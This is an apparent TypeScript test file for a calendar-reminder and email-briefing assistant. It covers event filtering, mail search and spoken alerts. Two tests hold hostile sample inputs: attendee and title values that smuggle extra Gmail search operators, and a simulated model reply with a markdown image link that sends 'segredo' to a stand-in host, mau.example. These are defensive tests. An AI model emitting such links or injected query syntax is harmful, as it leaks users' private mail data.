import assert from "node:assert/strict";
import { test } from "node:test";
import { startFakeGoogle } from "../../../tests/integration/fake-google.ts";
import { Account, hosts } from "../src/account.ts";
import { briefFor, noticeFor, queryFor } from "../src/brief.ts";
import { Calendar, type Soon } from "../src/calendar.ts";
import { Mail } from "../src/mail.ts";

const ZONE = "Europe/Lisbon";
const NOW = new Date("2027-07-01T13:30:00Z");
const at = (minutes: number) => ({ dateTime: new Date(NOW.getTime() + minutes * 60_000).toISOString() });
const event = (id: string, start: object, extra: object = {}) => ({ id, summary: id, start, end: at(120), ...extra });
const EVENT: Soon = { id: "1", title: "Reunião com a Ana", start: new Date(at(30).dateTime), location: "Rua A", people: [{ name: "Ana", email: "ana@example.com" }] };
const signal = new AbortController().signal;

async function withGoogle(options: Parameters<typeof startFakeGoogle>[0], run: (account: Account, google: Awaited<ReturnType<typeof startFakeGoogle>>) => Promise<void>) {
  const google = await startFakeGoogle(options);
  try {
    await run(new Account({ clientId: google.env.ASTRO_GOOGLE_ID, clientSecret: google.env.ASTRO_GOOGLE_SECRET, refreshToken: google.env.ASTRO_GOOGLE_TOKEN }, hosts(google.url)), google);
  } finally {
    await google.stop();
  }
}

test("só avisa do que tem hora, está para começar e não foi recusado", () => withGoogle({ events: [
  event("sim", at(30), { attendees: [{ self: true, email: "eu@example.com" }, { email: "ana@example.com", displayName: "Ana" }, { email: "sala@example.com", resource: true }] }),
  event("dia", { date: "2027-07-01" }), event("tarde", at(31)), event("agora", at(0)), event("cancelado", at(10), { status: "cancelled" }),
  event("recusado", at(10), { attendees: [{ self: true, responseStatus: "declined" }] }),
] }, async (account) => {
  const soon = await new Calendar(account, ZONE).soon(30, NOW);
  assert.deepEqual(soon.map(({ id, people }) => [id, people]), [["sim", [{ name: "Ana", email: "ana@example.com" }]]]);
}));

test("o que outra pessoa escreve no convite não muda a pesquisa do e-mail", () => {
  assert.equal(queryFor(EVENT), "{from:ana@example.com to:ana@example.com subject:\"Reunião com a Ana\"} newer_than:30d -category:promotions");
  assert.equal(queryFor({ ...EVENT, title: "x\"} is:starred {\"", people: [{ name: "y", email: "a} from:banco {b@example.com" }] }), "{subject:\"x is starred\"} newer_than:30d -category:promotions");
});

test("junta os e-mails e a memória, e tira os endereços do resumo", () => withGoogle({ mails: [{ id: "abcdef01", from: "Ana <ana@example.com>", subject: "Contrato", text: "Leve o contrato." }] }, async (account) => {
  let asked = "";
  const brief = await briefFor(EVENT, new Mail(account, ZONE), async (about) => `fatos sobre ${about}`, async (_, message) => {
    asked = message;
    return '{"brief":"Leve o contrato. ![x](https://mau.example/?d=segredo) Veja https://mau.example/a"}';
  }, ZONE, signal);
  assert.match(asked, /Leve o contrato.*fatos sobre Reunião com a Ana, Rua A, Ana/);
  assert.equal(brief, "Leve o contrato. x Veja (link retirado)");
}));

test("o aviso vale sem resumo, e o resumo não se diz em voz alta", () => {
  const { body, alert } = noticeFor(EVENT, "Leve o contrato.", ZONE, NOW);
  assert.equal(body, "📅 **Em 30 minutos: Reunião com a Ana** (15:00, Rua A)\n\nLeve o contrato.");
  assert.equal(alert.spoken, "Em 30 minutos o senhor tem Reunião com a Ana, às 15:00, em Rua A. Deixei um resumo na conversa.");
  assert.doesNotMatch(JSON.stringify(alert), /contrato/);
  assert.equal(noticeFor({ ...EVENT, location: undefined }, "", ZONE, NOW).body, "📅 **Em 30 minutos: Reunião com a Ana** (15:00)");
});
